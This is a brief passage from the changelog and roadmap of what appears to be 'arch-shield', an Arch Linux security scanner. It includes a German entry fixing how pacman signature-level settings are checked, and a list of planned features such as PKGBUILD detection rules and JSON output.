| 1.6.2 | 2026-12-30 | Fix: [3c] meldete `SigLevel = Required DatabaseOptional` als unsicher (Substring `Optional` traf `DatabaseOptional`). Prüfung jetzt über `pacman-conf`-aufgelöste Werte (Include, Vererbung, Package*/Database*-Präfixe), TrustAll nur Warnung, „nicht prüfbar" nie „OK", LocalFileSigLevel-Hinweis. 15/15 Fixture-Tests |

---

## Roadmap (Future)

### Planned
- [ ] Additional IOC sources
- [ ] Nushell shell integration improvements
- [ ] aarch64 architecture testing
- [ ] Additional PKGBUILD detection rules
- [ ] Configuration file for customizing scan behavior
- [ ] JSON output mode for programmatic use
- [ ] Integration with more AUR helpers (aura, pakku)

### Under Consideration
- [ ] GUI wrapper (TUI via dialog/whiptail)
- [ ] Automatic credential rotation assistance
- [ ] Integration with Arch Linux's official security tracker
- [ ] Support for non-systemd init systems (Artix OpenRC/runit)
- [ ] Package version pinning for known-safe versions

---

*For detailed commit history, see [GitHub commits](https://github.com/leckminartor/arch-shield/commits).*